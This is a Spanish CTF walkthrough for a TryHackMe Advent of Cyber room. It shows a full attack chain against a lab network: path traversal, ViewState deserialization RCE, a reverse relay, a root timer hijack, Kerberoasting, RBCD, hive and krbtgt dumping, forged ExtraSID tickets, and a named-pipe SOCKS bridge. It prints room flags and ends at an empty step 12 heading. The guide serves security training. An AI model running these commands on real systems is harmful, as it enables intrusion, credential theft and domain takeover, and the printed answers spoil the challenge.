# Side Quest 10: La Escalada del Monte Ransommit

Guía de [Side Quest 10: La Escalada del Monte Ransommit](https://tryhackme.com/room/sq10-the-scaling-of-mt-ransummit-3d4r), del Advent of Cyber 2026. 



La sala presenta una red con múltiples fronteras. Usa una Kali local conectada al perfil VPN proporcionado por la propia red. 
La puerta de enlace VPN está fuera del alcance; concéntrate en enumerar los objetivos indicados por la sala. 
Las direcciones, tokens y claves a continuación deben extraerse de tu instancia.  

En la versión de la sala completada en esta guía, el texto narrativo mencionaba 13 flags, pero la interfaz presentaba ocho preguntas. 
Las ocho respuestas correctas completaron la sala al 100 % y otorgan 120 puntos.

Para iniciar es necesario colocar las banderas de las salas anteriores en https://static-labs.tryhackme.cloud/sites/mt-ransummit-unlock/  

cuando esto está ok
Veremos como desbloquea la forma de union a la sala

when end
      <section id="resultPanel">
      <div class="thm-result thm-result-ok">
        <h2>Room unlocked</h2>
        <p class="thm-result-url">https://tryhackme.com/jr/sq10-the-scaling-of-mt-ransummit-3d4r</p>
        <div class="thm-result-actions">
          <a class="thm-btn thm-btn-primary" href="https://tryhackme.com/jr/sq10-the-scaling-of-mt-ransummit-3d4r" target="_blank" rel="noopener noreferrer">Open room</a>
          <button class="thm-btn" id="copyLink">Copy link</button>
        </div>
        <p id="copyMsg" class="thm-dev-msg"></p>
      </div></section>

el cual es  'https://tryhackme.com/jr/sq10-the-scaling-of-mt-ransummit-3d4r'

una vez entramos en este escenario indican que tenemos 2 días y una vpn personalizada, en mi caso , me ha dado problemas el cliente que usaba siempre de openvpn, tuve que actualizar y desde entonces 0 drama.

Para este escrito será basado en una versión portuguesa de https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4

por mi lado , siempre soy de validar la información y compartir al menos lo que en mi parecer ha sido mi experiencia.




Herramientas usadas: `curl`, Python 3 con `requests`, Mono y `ysoserial.net`, OpenSSH, `socat`, Impacket, `hashcat`, `smbclient`, `proxychains4`, `gcore`, SQL Server y Group Policy. Mantén las claves SSH, tickets Kerberos, hashes y hives fuera del árbol del repositorio, en archivos locales `0600`.

## 1. Preparar la red y localizar `stream-web`

Inicia la red por la interfaz de la sala y descarga el perfil VPN específico cuando termine la implementación. Identifica el CIDR de la red objetivo con `ip route show dev tun0`; no incluyas la puerta de enlace VPN en el alcance del escaneo. Enumera los puertos web en ese CIDR y revisa el encabezado o el contenido de los servicios encontrados. En la instancia analizada, `stream-web` era el servidor IIS/ASP.NET que servía `Default.aspx`.

```bash
ip route show dev tun0
nmap -Pn -sT -p 80,443 --open <CIDR_DE_LA_RED_OBJETIVO>
export STREAM_WEB='http://IP_STREAM_WEB'
curl -fsS "$STREAM_WEB/Default.aspx" -o stream-home.html
```

## 2. Leer archivos por `Download.aspx`

El parámetro `file` del endpoint de descarga acepta `../`, alcanzando archivos fuera del directorio previsto. Usa la ruta relativa para leer la primera prueba en `App_Data/flag.txt`:

```bash
curl -fsSG --data-urlencode 'file=../App_Data/flag.txt' \
  "$STREAM_WEB/Download.aspx"
```

El mismo problema permite leer `web.config`. Guarda el archivo localmente con permisos restringidos, ya que contiene material de autenticación:

```bash
umask 077
curl -fsSG --data-urlencode 'file=../web.config' \
  "$STREAM_WEB/Download.aspx" -o stream-web.config
```

En el XML, busca la dirección interna de `DataBus`, el token de servicio y la sección `machineKey`. Estos valores se necesitan en los siguientes pasos; no copies sus valores específicos para una guía pública.

Respuesta: `THM{th3_str34ns_publ1c_f4c3_7cb4a743}`

## 3. Usar la clave estática del ViewState

El `machineKey` expuesto en `web.config` firma el ViewState de ASP.NET. La página de inicio proporciona `__VIEWSTATEGENERATOR` y `__EVENTVALIDATION`. La firma observada es HMAC-SHA1 sobre los bytes del objeto LosFormatter concatenados con el generador de cuatro bytes en orden *little-endian*. El ViewState enviado en el formulario es el Base64 del objeto seguido del MAC.

Genera un payload LosFormatter con una herramienta de deserialización .NET, firmanlo con la `validationKey` de tu instancia y envía `__VIEWSTATE`, `__VIEWSTATEGENERATOR` y `__EVENTVALIDATION` a `POST /Default.aspx`. Primero usa un comando de verificación inofensivo, como `whoami`, y confirma el resultado antes de continuar. En la instancia analizada, el proceso se ejecutó como `iis apppool\cyphercreekstream`.

El [script de ViewState](scripts/sq10_viewstate_exec.py) lee la clave de la instancia en cada llamada y recibe la dirección del objetivo y la ruta de `ysoserial.exe` por variables de entorno. No copies la clave, el token de servicio ni los archivos temporarios al repositorio. Una prueba inicial:

```bash
export SQ10_STREAM_WEB='http://<IP_STREAM_WEB>'
export SQ10_YSOSERIAL='<CAMINHO_YSOSERIAL_EXE>'
python3 scripts/sq10_viewstate_exec.py 'whoami'
```

El POST puede responder HTTP 500 incluso cuando la ejecución funcionó; confirma `OUTPUT=200` y el resultado de `whoami` obtenido por el endpoint de descarga.

## 4. Consultar el bus interno

El `web.config` apunta el `DataBus` a un servicio interno que la Kali no alcanza directamente. A partir de la ejecución obtenida en `stream-web`, consulta `GET /api/queues` para enumerar las colas y `GET /api/peek?queue=gw.provision` para leer el mensaje retenido de aprovisionamiento. **Estas dos lecturas funcionaron sin el token de servicio**; el token del XML no es necesario en esta etapa. El mensaje de `gw.provision` entrega la IP de `creek-gw`, la cuenta `svc-databus` y su clave SSH actual. Guarda la clave localmente con permiso `0600` y no incluyas el valor en la guía.

En PowerShell de `stream-web`, usando el endpoint extraído de la configuración:

```powershell
$base = '<DATABUS_ENDPOINT_DO_WEB_CONFIG>'
(Invoke-WebRequest -UseBasicParsing -Uri "$base/api/queues").Content
(Invoke-WebRequest -UseBasicParsing -Uri "$base/api/peek?queue=gw.provision").Content
```

Las colas `gw.provision.bak` y `gw.deploy` traen claves diferentes: la primera fue rotada; la segunda pertenece a otra cuenta. Usa la clave actual indicada en `gw.provision`. Vuelve a consultar `/api/queues` antes de continuar: en la red analizada, `broker.identity` apareció después de que la red se renovara por necesidad de tiempo, sin acción específica en ese servicio. No es necesario renovar la red para forzar esa cola; usa la lista realmente publicada en tu instancia. `GET /api/peek?queue=broker.identity` devolvió un marcador de autoatestación del `stream-broker`, publicado desde `/root/flag.txt`; ese `marker` es la respuesta para **The Midnight Sweep**.

Respuesta: `THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}`


## 5. Cruzar la frontera hasta `creek-gw`

El SSH del gateway es accesible desde `stream-web`, pero filtrado para Kali. Desde el control del servidor web, crea un relay TCP inverso del puerto SSH de `creek-gw` a un puerto local de Kali. El [cliente PowerShell](scripts/sq10_reverse_client.ps1) en `stream-web` abre una conexión hacia la IP VPN de Kali, otra hacia `creek-gw:22` y copia los flujos en ambas direcciones con `CopyToAsync`. El [servidor Python](scripts/sq10_reverse_server.py) en Kali empareja esa conexión inversa con un puerto SSH local. El [lanzador](scripts/sq10_reverse_launch.py) entrega el cliente por ViewState. Configura la IP de la interfaz VPN de Kali y las IPs descubiertas en esta instancia:

```bash
export SQ10_VPN_IP='<IP_VPN_KALI>'
export SQ10_STREAM_WEB_IP='<IP_STREAM_WEB>'
export SQ10_REVERSE_PORT=45679
export SQ10_LOCAL_PORT=2200
python3 scripts/sq10_reverse_server.py
# En otro terminal, con SQ10_STREAM_WEB y SQ10_YSOSERIAL ya definidos:
python3 scripts/sq10_reverse_launch.py \
  --kali-vpn-ip "$SQ10_VPN_IP" --gateway-ip '<IP_CREEK_GW>' \
  --reverse-port "$SQ10_REVERSE_PORT"
```

Prueba el banner SSH en el puerto local antes de usar la clave y conéctate como `svc-databus` por el relay. El cliente PowerShell mantiene la conexión en bucle; inicia otro proceso del lanzador cuando necesites una sesión SSH simultánea. Guarda los PID y las rutas de los scripts remotos para detenerlos y eliminarlos al terminar el laboratorio, incluido `C:\Windows\Temp\sq10_reverse_relay.log`.

En el gateway, revisa los permisos de `/opt/databus/bin/spool-maint.sh` y la configuración de `databus-maint.service`/timer. La cuenta `svc-databus` puede modificar el script que ejecuta el timer como root. Haz una copia del original y registra su SHA-256. Inserta temporalmente, **antes del `exit 0`**, una acción que lea `/root/flag.txt` hacia un archivo accesible para el usuario. Espera la ejecución del timer, lee la prueba, restaura el script original y confirma que el SHA-256 volvió al valor inicial. El intervalo observado del timer fue de aproximadamente dos minutos. La flag del gateway es diferente del marcador de la cola `broker.identity`.

Una forma de hacer la modificación sin cambiar el inode ni los metadatos del script es escribir su contenido por `r+` y restaurarlo desde la copia por el mismo método. El marcador de salida a continuación queda solo en el laboratorio:

```bash
umask 077
script=/opt/databus/bin/spool-maint.sh
cp "$script" /tmp/sq10-spool-maint.original
sha256sum "$script" /tmp/sq10-spool-maint.original
python3 - <<'PY'
from pathlib import Path
p = Path('/opt/databus/bin/spool-maint.sh')
original = p.read_text()
assert original.count('exit 0') == 1
injected = original.replace('exit 0',
    'install -m 0600 -o svc-databus '
    '/root/flag.txt /tmp/sq10-gateway-flag.txt\nexit 0')
with p.open('r+') as f:
    f.write(injected)
    f.truncate()
PY
systemctl list-timers --all | grep databus
# Después de que el timer ejecute: cat /tmp/sq10-gateway-flag.txt
python3 - <<'PY'
from pathlib import Path
p = Path('/opt/databus/bin/spool-maint.sh')
with p.open('r+') as f:
    f.write(Path('/tmp/sq10-spool-maint.original').read_text())
    f.truncate()
PY
sha256sum "$script" /tmp/sq10-spool-maint.original
rm -f /tmp/sq10-gateway-flag.txt /tmp/sq10-spool-maint.original
```

Confirma el destino escrito en el script y el usuario efectivo del timer antes de aplicarlo. Si el archivo no tiene un único `exit 0`, adapta la inserción al contenido observado; el `assert` evita sobrescribir una versión inesperada.

Respuesta: `THM{d4ta_bus_t1m3r_r00t_246601b9}`

## 6. Continuar hacia la red interna

El DNS y la enumeración de la red desde el gateway identificaron `creek-fs`, `DC-CREEK` y `DC-CYPHER`. Anota las IPs obtenidas en tu instancia. `DC-CREEK` pertenece al dominio hijo; `DC-CYPHER`, al dominio padre; la cadena prosigue por una relación de confianza con `RANSOMMIT`.

El archivo `/etc/sssd/sssd.conf` del gateway revela una cuenta de servicio para consultas LDAP. Repite la técnica temporal del timer con una acción que extraiga solo `ldap_default_authtok`, guárdala en un archivo temporal de propiedad de `svc-databus` y modo `0600`, y restaura el script inmediatamente después de la ejecución. Elimina ese archivo del gateway después de copiarlo a una carpeta `0700` en Kali. No incluyas la contraseña en comandos persistidos en el historial, capturas de pantalla o repositorios. Un salto de línea al final del archivo invalida el bind LDAP; elimínalo antes de la autenticación. La enumeración de usuarios, grupos, SPNs y ACL del dominio hijo señaló a `svc-bkpexec` como cuenta con SPN y permiso `WRITE_PROP` en el objeto de computadora `CREEK-FS$`.

## 7. Asumir el servidor de archivos vía RBCD

Reenvía Kerberos, LDAP y SMB de `DC-CREEK` por la sesión SSH del gateway. El puerto 445 local es necesario para la operación SAMR de Impacket; en este laboratorio, el EPM en el puerto 135 no estaba reenviado y requirió el ajuste descrito a continuación. Mantén los túneles en ejecución durante toda la etapa.

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -L 127.0.0.1:88:<DC_CREEK>:88 \
  -L 127.0.0.1:389:<DC_CREEK>:389 \
  -L 127.0.0.1:2445:<DC_CREEK>:445 \
  svc-databus@127.0.0.1
sudo -v
sudo socat TCP-LISTEN:445,bind=127.0.0.1,reuseaddr,fork TCP:127.0.0.1:2445 &
```

`ssh -fN` deja el túnel en segundo plano; `socat` también necesita continuar mientras Impacket usa SAMR. En distribuciones que permiten puertos privilegiados a usuarios comunes, `sudo` puede omitirse. Registra los PID para detener ambos al final.

Solicita el ticket de servicio de `svc-bkpexec` y prueba la recuperación de la contraseña con el modo Kerberos 5 TGS-REP etype 23 (`13100`) de hashcat. Mantén el hash, la lista de palabras y la contraseña en archivos locales con permisos restringidos.

```bash
umask 077
sssd_pass=$(tr -d '\r\n' < <ARQUIVO_SENHA_SSSD_0600>)
impacket-GetUserSPNs "CREEK.CYPHER.LOCAL/svc-sssd:$sssd_pass" \
  -dc-ip 127.0.0.1 -request-user svc-bkpexec -outputfile <TGS_HASH>
unset sssd_pass
hashcat -m 13100 -a 0 <TGS_HASH> <WORDLIST> \
  --outfile-format=2 -o <ARQUIVO_SENHA>
```

Confirma que `ms-DS-MachineAccountQuota` permite crear una cuenta temporal y que el atributo `msDS-AllowedToActOnBehalfOfOtherIdentity` de `CREEK-FS$` está vacío antes de modificarlo. Crea una cuenta de computadora temporal, escribe en ella la delegación basada en recursos y solicita un ticket CIFS para `Administrator`.

```bash
umask 077
openssl rand -base64 24 > ./sq10_machine_pass
python3 scripts/sq10_addcomputer_samr.py \
  --domain CREEK.CYPHER.LOCAL --netbios CREEK --user svc-bkpexec \
  --password-file <ARQUIVO_SENHA_BKPEXEC> \
  --computer-name 'SQ10RB$' --computer-pass-file ./sq10_machine_pass \
  --dc-ip 127.0.0.1
bkpexec_pass=$(cat <ARQUIVO_SENHA_BKPEXEC>)
machine_pass=$(cat ./sq10_machine_pass)
impacket-rbcd "CREEK.CYPHER.LOCAL/svc-bkpexec:$bkpexec_pass" \
  -delegate-to 'CREEK-FS$' -delegate-from 'SQ10RB$' \
  -action write -dc-ip 127.0.0.1
impacket-getST "CREEK.CYPHER.LOCAL/SQ10RB\$:$machine_pass" \
  -spn cifs/creek-fs.creek.cypher.local -impersonate Administrator \
  -dc-ip 127.0.0.1
unset bkpexec_pass machine_pass
```

El [wrapper SAMR](scripts/sq10_addcomputer_samr.py) sustituye la consulta al EPM/135 por `ncacn_np:127.0.0.1[\pipe\samr]` y llama a `addcomputer.py` de Impacket vía `runpy`, leyendo las contraseñas de los dos archivos `0600`. En una ruta directa al controlador, el `impacket-addcomputer` normal también funciona. La expansión de las variables en los dos comandos siguientes evita escribir las contraseñas en el historial del shell; los procesos aún las reciben como argumentos durante la ejecución, así que usa solo la Kali de laboratorio.

Abre un túnel separado hacia `creek-fs:445` por la misma cuenta del gateway, usando otro puerto local, y lee la flag en el perfil de Administrator con el ticket obtenido. Ese SSH consume otra conexión del relay inverso; si es necesario, inicia otro cliente en `stream-web`. Ajusta la ruta del caché según el directorio en que se ejecutó `getST`.

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -L 127.0.0.1:1445:<IP_CREEK_FS>:445 svc-databus@127.0.0.1
export KRB5CCNAME="$PWD/Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache"
smbclient --use-kerberos=required -p 1445 -I 127.0.0.1 \
  '//creek-fs.creek.cypher.local/C$'
# Dentro de smbclient: cd Users/Administrator/Desktop; get flag.txt
```

Después de preservar cualquier secreto de máquina necesario para la siguiente etapa, elimina la delegación con `impacket-rbcd -action flush`. El atributo RBCD estaba vacío antes de la modificación en esta instancia; si hay un valor original en la tuya, haz copia de seguridad y restáuralo en lugar de usar `flush`. El intento de eliminar `SQ10RB$` con `svc-bkpexec` fue denegado porque el creador no recibió `DELETE` en el objeto. Anota el nombre y SID de la cuenta temporal para eliminarla cuando obtengas privilegio administrativo en el dominio hijo.

Respuesta: `THM{rbcd_s4u_creek_fs_e9c100ed}`

## 8. Usar la identidad de `creek-fs` en el controlador hijo

La cuenta de computadora `CREEK-FS$` pertenece al grupo `Backup Operators` en el dominio hijo. Con el ticket CIFS de Administrator en el servidor de archivos, es posible guardar copias temporales de los hives `SYSTEM` y `SECURITY` por el servicio Remote Registry. El `secretsdump` remoto se trabó en la lectura de LSA en esta ejecución; guardar los hives y analizarlos **offline** funcionó. El Impacket espera SMB en el puerto 445 local, así que reenvía el puerto del túnel SMB del FS a otra dirección de loopback:

```bash
sudo -v
sudo socat TCP-LISTEN:445,bind=127.0.0.2,reuseaddr,fork TCP:127.0.0.1:1445 &
export KRB5CCNAME=<CACHE_CIFS_ADMINISTRADOR_FS>
impacket-reg -k -no-pass -target-ip 127.0.0.2 \
  creek.cypher.local/Administrator@creek-fs.creek.cypher.local \
  save -keyName 'HKLM\SYSTEM' -o 'C:\Windows\Temp'
impacket-reg -k -no-pass -target-ip 127.0.0.2 \
  creek.cypher.local/Administrator@creek-fs.creek.cypher.local \
  save -keyName 'HKLM\SECURITY' -o 'C:\Windows\Temp'
smbclient --use-kerberos=required -p 1445 -I 127.0.0.1 \
  '//creek-fs.creek.cypher.local/C$' \
  -c 'get Windows/Temp/SYSTEM.save ./fs_SYSTEM.save; get Windows/Temp/SECURITY.save ./fs_SECURITY.save'
impacket-secretsdump -system ./fs_SYSTEM.save -security ./fs_SECURITY.save LOCAL
```

Guarda solo el NT hash de la entrada `$MACHINE.ACC` de `CREEK-FS$` en un archivo local `0600`. Después de extraerlo, elimina las copias `SYSTEM.save` y `SECURITY.save` del servidor de archivos. La autenticación SMB como cuenta de máquina con este hash permitió usar el recurso administrativo de `DC-CREEK`. En el archivo de autenticación de Samba, usa `username = CREEK-FS$`, `domain = CREEK` y `password = <NT_HASH>`, con permiso `0600`.

```bash
smbclient --pw-nt-hash -A <AUTH_FILE_0600> -p <PORTA_SMB_DC_CREEK> \
  -I 127.0.0.1 '//dc-creek.creek.cypher.local/C$' \
  -c 'backup on; get Users/Administrator/Desktop/flag.txt ./flag-dc-creek.txt'
```

El modo `backup on` es necesario para leer el archivo con el privilegio de backup de la cuenta. La prueba del controlador hijo se obtuvo directamente de `Users/Administrator/Desktop/flag.txt`.

Respuesta: `THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}`

## 9. Recuperar la clave del dominio hijo

El mismo privilegio de backup de `CREEK-FS$` permite guardar `SYSTEM` y `SECURITY` de `DC-CREEK`. Repite `impacket-reg save` usando el NT hash de la cuenta del servidor de archivos y `-target-ip` apuntando al loopback que reenvía al controlador. Descarga los dos archivos de `C:\Windows\Temp` por el recurso `C$` con `backup on` y analízalos offline:

```bash
impacket-reg -hashes ':<NT_HASH_CREEK_FS>' -target-ip 127.0.0.1 \
  'creek.cypher.local/CREEK-FS$@dc-creek.creek.cypher.local' \
  save -keyName 'HKLM\SYSTEM' -o 'C:\Windows\Temp'
# Repite con HKLM\SECURITY.
smbclient --pw-nt-hash -A <AUTH_CREEK_FS_0600> -p <PORTA_SMB_DC_CREEK> \
  -I 127.0.0.1 '//dc-creek.creek.cypher.local/C$' \
  -c 'backup on; get Windows/Temp/SYSTEM.save ./dc_SYSTEM.save; get Windows/Temp/SECURITY.save ./dc_SECURITY.save'
impacket-secretsdump -system ./dc_SYSTEM.save -security ./dc_SECURITY.save LOCAL
```

La entrada `$MACHINE.ACC` ahora corresponde a `DC-CREEK$`. Guarda solo su NT hash en archivo restringido y borra las exportaciones del controlador. Una cuenta de controlador puede consultar los secretos del propio dominio por el protocolo DRSUAPI. Como ese RPC usa el puerto 135 y un puerto dinámico, crea un SOCKS por SSH del gateway y configura `proxychains4`:

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -D 127.0.0.1:1082 svc-databus@127.0.0.1
```

```text
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1082
```

```bash
proxychains4 -q -f <PROXYCHAINS_CONFIG> \
  impacket-secretsdump -hashes ':<NT_HASH_DC_CREEK>' \
  -target-ip <IP_DC_CREEK> -dc-ip <IP_DC_CREEK> \
  -just-dc-user 'CREEK\krbtgt' \
  'creek.cypher.local/DC-CREEK$@dc-creek.creek.cypher.local'
```

Este comando devolvió el hash de `krbtgt` del dominio hijo. Genera los argumentos sensibles a partir de archivos `0600`, en lugar de escribirlos directamente en el historial. Borra los hives locales y los tickets temporarios al terminar el análisis.

Con el hash de `krbtgt`, un ticket temporal de Administrator del dominio hijo también permite completar la limpieza de la cuenta `SQ10RB$`, que `svc-bkpexec` no podía eliminar. La operación se hizo por SAMR a través del SOCKS y confirmó `Successfully deleted SQ10RB$`; el atributo RBCD ya había sido restaurado al valor vacío. No mantengas tickets forjados más allá del laboratorio.

## 10. Cruzar la confianza entre hijo y padre

El dominio hijo `creek.cypher.local` confía en `cypher.local` dentro del mismo bosque. Descubre los SIDs de ambos dominios en tu instancia; el RID `519` en el dominio padre identifica `Enterprise Admins`. Con el hash de `krbtgt` del hijo, el [script de ticket](scripts/sq10_forge_ticket.py) crea un TGT temporal de Administrator del hijo con el SID adicional del grupo del padre. El script lee el hash de un archivo `0600` y no lo imprime.

```bash
python3 scripts/sq10_forge_ticket.py \
  --krbtgt-hash-file <ARQUIVO_HASH_KRBTGT_FILHO> \
  --child-sid '<SID_DOMINIO_FILHO>' --parent-sid '<SID_DOMINIO_PAI>' \
  --child-domain creek.cypher.local --output-dir ./tickets
export KRB5CCNAME="$PWD/tickets/Administrator.ccache"
```

Reenvía por el SOCKS los puertos necesarios de los controladores hijo y padre. En Kali, configura `proxychains4` con `socks5 127.0.0.1 1082` y usa el [wrapper DNS](scripts/sq10_dns_wrapper.py) para mapear los nombres de ambos dominios a las IPs internas solo en el proceso de Impacket. El mapa de la instancia analizada usó el dominio hijo y su DC en `.30` y el padre y su DC en `.31`; rehaz el descubrimiento. Solicita el ticket CIFS del controlador padre vía referral Kerberos:

```bash
export SQ10_DNS_MAP='creek.cypher.local=<IP_DC_CREEK>,dc-creek.creek.cypher.local=<IP_DC_CREEK>,cypher.local=<IP_DC_CYPHER>,dc-cypher.cypher.local=<IP_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_CONFIG> python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/getST.py -k -no-pass \
  -spn cifs/DC-CYPHER.cypher.local creek.cypher.local/Administrator
```

El ticket resultante `Administrator@cifs_DC-CYPHER.cypher.local@CYPHER.LOCAL.ccache` permitió autenticación en el recurso administrativo y ejecución remota como SYSTEM. Úsalo para leer `C:\Users\Administrator\Desktop\flag.txt` en `DC-CYPHER`; no incluya la respuesta completa en la guía pública. El `psexec` de Impacket puede emitir `STATUS_PIPE_BROKEN` en la salida después de que la lectura se completó, incluso cuando eliminó el servicio y el ejecutable temporario.

Para solicitar tickets en el bosque `RANSOMMIT`, obtén antes un **TGT nativo del dominio padre**. El TGT del hijo con ExtraSID sirvió para entrar al padre, pero su caché CIFS no es un TGT reutilizable para los servicios del otro bosque. Con el ticket CIFS administrativo del padre, haz un DCSync puntual de `CYPHER\krbtgt` y guarda la salida en archivo privado:

```bash
umask 077
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/secretsdump.py \
  -k -no-pass -dc-ip <IP_DC_CYPHER> -target-ip <IP_DC_CYPHER> \
  -just-dc-user 'CYPHER\krbtgt' -just-dc-ntlm \
  -outputfile <PREFIXO_PRIVADO> \
  'creek.cypher.local/Administrator@DC-CYPHER.cypher.local'
```

Extrae solo el NT hash de `krbtgt` del archivo creado y genera el TGT nativo con el SID del dominio padre ya identificado. Hazlo en una carpeta `0700` y no imprimes el hash:

```bash
parent_hash=$(cat <ARQUIVO_HASH_KRBTGT_PAI_0600>)
impacket-ticketer -nthash "$parent_hash" -domain-sid '<SID_DOMINIO_PAI>' \
  -domain cypher.local Administrator
unset parent_hash
chmod 600 Administrator.ccache
export KRB5CCNAME="$PWD/Administrator.ccache"
```

Respuesta: `THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}`

## 11. Llegar al bosque SUMMIT

El `DC-CYPHER` tiene una confianza de bosque bidireccional con `ransommit.summit`. El controlador final `SUMMIT-DC` era alcanzable **desde DC-CYPHER**, pero no desde Kali ni desde `creek-gw`. La confianza permitió consultar LDAP y `SYSVOL` de SUMMIT usando la identidad del controlador padre, pero no dio acceso a `C$`. Los grupos administrativos de SUMMIT no contenían miembros del bosque CYPHER; por lo tanto, era necesario encontrar un permiso o credencial propio del bosque final.

Los puertos altos abiertos temporalmente por `netsh interface portproxy` en `DC-CYPHER` no atravesaron la ACL entre capas y fueron eliminados junto con la regla de firewall. El puerto 80 libre también quedó bloqueado. Para permitir herramientas de Kali sin alterar los servicios de red existentes, creamos un relay sobre un **canal con nombre SMB** en el recurso `IPC$` ya accesible desde `DC-CYPHER`. El [servidor PowerShell](scripts/sq10_pipe_bridge_parent.ps1) temporal en el controlador vincula cada conexión del canal a un destino permitido en la subred interna; el [cliente Python](scripts/sq10_pipe_bridge_kali.py) autenticado por Kerberos en `IPC$` expone SOCKS local en Kali. La prueba confirmó conexiones Kali → `SUMMIT-DC` en los puertos 88, 389 y 445.

Los scripts públicos del puente reciben el nombre del canal, el CIDR permitido y la dirección del pivote como parámetros. Confirma esos valores en tu instancia antes de usarlos. El [uploader SMB](scripts/sq10_pipe_bridge_upload.py) envía el [servidor PowerShell](scripts/sq10_pipe_bridge_parent.ps1) al controlador. Una secuencia reproducible es:

```bash
# Kali: usa el ticket CIFS de DC-CYPHER y el SOCKS externo 1082 del gateway.
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_pipe_bridge_upload.py \
  --parent-ip '<IP_DC_CYPHER>' --parent-name 'DC-CYPHER.cypher.local' \
  --username Administrator --domain CREEK.CYPHER.LOCAL \
  --source scripts/sq10_pipe_bridge_parent.ps1 \
  --remote-path 'Temp\sq10_pipe_bridge_parent.ps1'
```

En `DC-CYPHER`, en una sesión PowerShell SYSTEM obtenida con el ticket CIFS, inicia el servidor y anota el PID devuelto:

```powershell
$bridge = Start-Process -FilePath powershell.exe -WindowStyle Hidden -PassThru `
  -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\sq10_pipe_bridge_parent.ps1 -PipeName SQ10BRIDGE -AllowedCidr <CIDR_RED_INTERNA>'
$bridge.Id
```

```bash
# Kali: usa el mismo nombre de canal y pivote configurados en el servidor.
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_pipe_bridge_kali.py \
  --parent-ip '<IP_DC_CYPHER>' --parent-name 'DC-CYPHER.cypher.local' \
  --username Administrator --domain CREEK.CYPHER.LOCAL \
  --pipe-name SQ10BRIDGE --socks 1083
```

Para las herramientas que necesiten alcanzar el bosque final, usa otro archivo `proxychains4` con `socks5 127.0.0.1 1083`. Aumenta los tiempos de conexión y lectura para la latencia de los puentes encadenados:

```bash
install -d -m 700 ./sq10-private
cat > ./sq10-private/proxychains-summit.conf <<'EOF'
strict_chain
proxy_dns
tcp_connect_time_out 60000
tcp_read_time_out 120000
[ProxyList]
socks5 127.0.0.1 1083
EOF
```

Sustituye `<PROXYCHAINS_SUMMIT_1083>` a continuación por la ruta absoluta de ese archivo. Al terminar, detén el cliente local; en el controlador, confirma que el PID anotado corresponde al script `sq10_pipe_bridge_parent.ps1`, deténlo y elimina solo ese archivo temporario.

Por LDAP de SUMMIT, enumera computadoras, cuentas con SPN, grupos y sus miembros. `G-ShardCustodians` contiene cinco custodios, coherentes con las cinco partes de la clave citadas en la sala. `G-VaultKeepers` y `G-WalletOps` son relevantes para la bóveda y la cartera. La cuenta de servicio SQL tiene SPN `MSSQLSvc/summit-sql...:1433`; un TGS etype 23 pudo solicitarse por Kerberos a través de la confianza y del relay. Para eso, usa el **TGT nativo del padre** creado arriba, el SOCKS interno del puente y el mapa DNS actualizado con `ransommit.summit` y `SUMMIT-DC.ransommit.summit`:

```bash
export SQ10_DNS_MAP="$SQ10_DNS_MAP,ransommit.summit=<IP_SUMMIT_DC>,summit-dc.ransommit.summit=<IP_SUMMIT_DC>"
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  -k -no-pass -target-domain ransommit.summit \
  -dc-ip <IP_SUMMIT_DC> -dc-host SUMMIT-DC.ransommit.summit \
  -request-user svc_sqlsummit -outputfile <TGS_SQLSUMMIT_0600> \
  cypher.local/Administrator
```

`rockyou` y una lista amplia de términos del escenario fallaron. Un secreto recuperado antes en el dominio CREEK sugirió probar palabras estacionales y temáticas seguidas de cuatro dígitos y un símbolo. Comienza con años cercanos al evento; el ejemplo a continuación incluye las estaciones y símbolos comunes, sin publicar la contraseña:

```bash
umask 077
python3 - <<'PY' > /tmp/sq10_summit_candidates.txt
roots = ('Spring', 'Summer', 'Autumn', 'Winter', 'Summit', 'Wallet', 'Ledger')
for root in roots:
    for spelling in (root, root.lower(), root.upper()):
        for number in range(2019, 2031):
            for suffix in ('', '!', '@', '#'):
                print(f'{spelling}{number:04d}{suffix}')
PY
hashcat -m 13100 -a 0 --potfile-disable --outfile-format=2 \
  <TGS_SQLSUMMIT_0600> /tmp/sq10_summit_candidates.txt \
  -o <ARQUIVO_SENHA_SQLSUMMIT_0600>
```

Si el primer rango no recupera la contraseña, amplía `range(2019, 2031)` a `range(10000)` y ejecuta la prueba offline de nuevo. No uses la lista como spray contra servicios.

Valida la contraseña recuperada con un bind LDAP y una autenticación SMB en SUMMIT antes de continuar. Guarda el TGS, la lista y la contraseña solo en archivos temporarios privados; la guía no publica ninguno de esos valores.

## 12. Obtener la identidad del controlador SUMMIT por la CA

